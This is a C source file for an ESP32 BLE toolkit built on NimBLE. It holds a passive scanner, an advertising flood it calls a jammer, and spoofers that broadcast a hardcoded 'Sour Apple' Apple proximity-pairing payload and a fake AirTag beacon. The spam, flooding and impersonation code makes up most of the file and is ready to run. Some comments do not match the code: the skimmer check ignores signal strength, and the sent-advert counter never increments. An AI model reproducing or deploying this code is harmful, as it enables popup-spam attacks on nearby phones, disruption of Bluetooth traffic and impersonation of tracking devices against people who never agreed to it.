/**
 * @file div_ble.c
 * @brief BLE toolkit on NimBLE: passive scanner/sniffer, advertising jammer and
 *        Apple / AirTag advertisement spoofers.
 */
#include "div_ble.h"

#include <stdio.h>
#include <string.h>

#include "esp_heap_caps.h"
#include "esp_log.h"
#include "esp_random.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "host/ble_hs.h"
#include "host/util/util.h"
#include "nimble/nimble_port.h"

#include "ble_time.h"

static const char *TAG = "DIV_BLE";

#define MAX_DEV 24

static struct {
    bool inited;
    bool synced;
    uint8_t own_addr_type;

    bool scanning;
    volatile uint32_t adv_total;
    div_ble_dev_t dev[MAX_DEV];
    volatile int dev_n;

    bool jamming;
    volatile uint32_t adv_sent;
    bool spoofing;
} S;

/* ───────────────────────── helpers ───────────────────────── */

static void adv_restart_later(void)
{
    /* NimBLE needs the advertising instance restarted after a completion. */
    if (!S.jamming && !S.spoofing) return;
    struct ble_gap_adv_params p = {0};
    p.conn_mode = BLE_GAP_CONN_MODE_NON;
    p.disc_mode = BLE_GAP_DISC_MODE_GEN;
    p.itvl_min = 0x20;
    p.itvl_max = 0x20;
    ble_gap_adv_start(S.own_addr_type, NULL, BLE_HS_FOREVER, &p, NULL, NULL);
}

static int gap_cb(struct ble_gap_event *event, void *arg)
{
    (void)arg;
    switch (event->type) {
    case BLE_GAP_EVENT_DISC: {
        const struct ble_gap_disc_desc *d = &event->disc;
        const uint8_t *data = d->data;
        int len = d->length_data;
        if (data == NULL || len <= 0) return 0;

        S.adv_total++;

        char name[24] = {0};
        uint16_t company = 0;
        uint8_t apple_type = 0;

        int i = 0;
        while (i + 2 <= len) {
            uint8_t tlen = data[i];
            uint8_t type = data[i + 1];
            if (tlen == 0 || i + 2 + (int)(tlen - 1) > len) break;
            const uint8_t *val = data + i + 2;
            int vlen = tlen - 1;

            if ((type == 0x09 || type == 0x08) && vlen > 0) {
                int n = vlen < (int)sizeof(name) - 1 ? vlen : (int)sizeof(name) - 1;
                memcpy(name, val, n);
                name[n] = '\0';
            } else if (type == 0xFF && vlen >= 2) {
                company = (uint16_t)(val[0] | (val[1] << 8));
                if (company == 0x004C && vlen >= 3) {
                    apple_type = val[2];
                }
            }
            i += 1 + tlen;
        }

        /* de-duplicate by address, refresh rssi */
        for (int k = 0; k < S.dev_n; k++) {
            if (memcmp(S.dev[k].addr, d->addr.val, 6) == 0) {
                S.dev[k].rssi = d->rssi;
                if (name[0]) {
                    size_t nl = strlen(name);
                    if (nl > sizeof(S.dev[k].name) - 1) nl = sizeof(S.dev[k].name) - 1;
                    memcpy(S.dev[k].name, name, nl);
                    S.dev[k].name[nl] = '\0';
                }
                S.dev[k].company = company;
                S.dev[k].apple_type = apple_type;
                return 0;
            }
        }
        if (S.dev_n >= MAX_DEV) return 0;

        div_ble_dev_t *e = &S.dev[S.dev_n];
        memcpy(e->addr, d->addr.val, 6);
        e->rssi = d->rssi;
        memset(e->name, 0, sizeof(e->name));
        if (name[0]) {
            size_t nl = strlen(name);
            if (nl > sizeof(e->name) - 1) nl = sizeof(e->name) - 1;
            memcpy(e->name, name, nl);
            e->name[nl] = '\0';
        }
        e->company = company;
        e->apple_type = apple_type;
        S.dev_n++;
        return 0;
    }
    case BLE_GAP_EVENT_DISC_COMPLETE:
        S.scanning = false;
        return 0;
    case BLE_GAP_EVENT_ADV_COMPLETE:
        adv_restart_later();
        return 0;
    default:
        return 0;
    }
}

static bool wait_sync(uint32_t ms)
{
    uint32_t waited = 0;
    while (!ble_hs_synced()) {
        if (waited >= ms) return false;
        vTaskDelay(pdMS_TO_TICKS(20));
        waited += 20;
    }
    return true;
}

/* ───────────────────────── init ───────────────────────── */

bool div_ble_init(void)
{
    if (S.inited) return true;

    /* ble_time_init() owns the NimBLE host; the toolkit only borrows it. */
    if (!wait_sync(2000)) {
        ESP_LOGE(TAG, "BLE host not running (heap guard skipped it?)");
        return false;
    }

    if (ble_hs_id_infer_auto(0, &S.own_addr_type) != 0) {
        ESP_LOGE(TAG, "addr infer failed");
        return false;
    }

    ble_time_suspend();   /* we take the advertiser from here */
    S.inited = true;
    return true;
}

bool div_ble_ready(void) { return S.inited; }

/* ───────────────────────── scanner ───────────────────────── */

bool div_ble_scan_start(void)
{
    if (!div_ble_init()) return false;
    if (S.scanning) return true;

    S.dev_n = 0;
    S.adv_total = 0;

    struct ble_gap_disc_params p = {0};
    p.passive = 1;         /* no scan requests: stays invisible */
    p.itvl = 0x50;
    p.window = 0x30;
    p.filter_duplicates = 0;

    int rc = ble_gap_disc(S.own_addr_type, BLE_HS_FOREVER, &p, gap_cb, NULL);
    if (rc != 0) {
        ESP_LOGE(TAG, "disc start rc=%d", rc);
        return false;
    }
    S.scanning = true;
    ESP_LOGW(TAG, "BLE scan started");
    return true;
}

void div_ble_scan_stop(void)
{
    if (!S.scanning) return;
    ble_gap_disc_cancel();
    S.scanning = false;
}

bool div_ble_scan_running(void) { return S.scanning; }

int div_ble_scan_count(void) { return S.dev_n; }

uint32_t div_ble_adv_total(void) { return S.adv_total; }

int div_ble_scan_results(div_ble_dev_t *out, int max)
{
    int n = S.dev_n;
    if (n > max) n = max;
    for (int i = 0; i < n; i++) out[i] = S.dev[i];
    return n;
}

/** Skimmers: Apple-typed advertisers with no name and a strong RSSI nearby. */
int div_ble_skimmers(void)
{
    int n = 0;
    for (int i = 0; i < S.dev_n; i++) {
        if (S.dev[i].name[0] == '\0' && S.dev[i].apple_type != 0) n++;
    }
    return n;
}

/* ───────────────────────── advertiser ───────────────────────── */

static bool adv_begin(const uint8_t *data, int len)
{
    if (ble_gap_adv_set_data(data, len) != 0) {
        ESP_LOGE(TAG, "adv set data failed");
        return false;
    }
    struct ble_gap_adv_params p = {0};
    p.conn_mode = BLE_GAP_CONN_MODE_NON;
    p.disc_mode = BLE_GAP_DISC_MODE_GEN;
    p.itvl_min = 0x20;   /* 20 ms: fastest legacy interval */
    p.itvl_max = 0x20;

    int rc = ble_gap_adv_start(S.own_addr_type, NULL, BLE_HS_FOREVER, &p, gap_cb, NULL);
    if (rc != 0) {
        ESP_LOGE(TAG, "adv start rc=%d", rc);
        return false;
    }
    return true;
}

/* Apple "Nearby Action" / "Proximity Pairing" payloads (type, value). */
static const uint8_t k_sour_apple[] = {
    0x1e, 0xff, 0x4c, 0x00, 0x07, 0x19, 0x07, 0x0e, 0x20, 0x75, 0xaa,
    0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

/* Apple Find My / AirTag style beacon (type 0x12). */
static const uint8_t k_airtag[] = {
    0x1e, 0xff, 0x4c, 0x00, 0x12, 0x19, 0x10, 0xaa, 0xbb,
    0xcc, 0xdd, 0xee, 0xff, 0x11, 0x22, 0x33, 0x44,
    0x55, 0x66, 0x77, 0x88, 0x99, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

bool div_ble_jam_start(void)
{
    if (!div_ble_init()) return false;
    div_ble_stop_all();
    div_ble_init();

    /* Randomised manufacturer payload, refreshed on every restart. */
    uint8_t buf[31];
    memset(buf, 0, sizeof(buf));
    buf[0] = 0x1e;
    buf[1] = 0xff;
    buf[2] = 0x59;                       /* random company id */
    buf[3] = 0x00;
    for (int i = 4; i < 31; i++) buf[i] = (uint8_t)esp_random();

    S.adv_sent = 0;
    if (!adv_begin(buf, sizeof(buf))) return false;
    S.jamming = true;
    ESP_LOGW(TAG, "BLE jammer started");
    return true;
}

void div_ble_jam_stop(void)
{
    if (!S.jamming) return;
    S.jamming = false;
    ble_gap_adv_stop();
}

bool div_ble_jam_running(void) { return S.jamming; }

uint32_t div_ble_adv_sent(void) { return S.adv_sent; }

bool div_ble_spoof_start(div_spoof_kind_t kind)
{
    if (!div_ble_init()) return false;
    div_ble_stop_all();
    div_ble_init();

    const uint8_t *data;
    int len;
    switch (kind) {
    case DIV_SPOOF_AIRTAG:
        data = k_airtag;
        len = (int)sizeof(k_airtag);
        break;
    case DIV_SPOOF_SOUR_APPLE:
    default:
        data = k_sour_apple;
        len = (int)sizeof(k_sour_apple);
        break;
    }

    if (!adv_begin(data, len)) return false;
    S.spoofing = true;
    ESP_LOGW(TAG, "BLE spoofer started (kind %d)", (int)kind);
    return true;
}

void div_ble_spoof_stop(void)
{
    if (!S.spoofing) return;
    S.spoofing = false;
    ble_gap_adv_stop();
}

bool div_ble_spoof_running(void) { return S.spoofing; }

void div_ble_stop_all(void)
{
    if (S.scanning) div_ble_scan_stop();
    if (S.jamming) div_ble_jam_stop();
    if (S.spoofing) div_ble_spoof_stop();
    if (S.inited) {
        ble_time_resume();
        S.inited = false;
    }
}
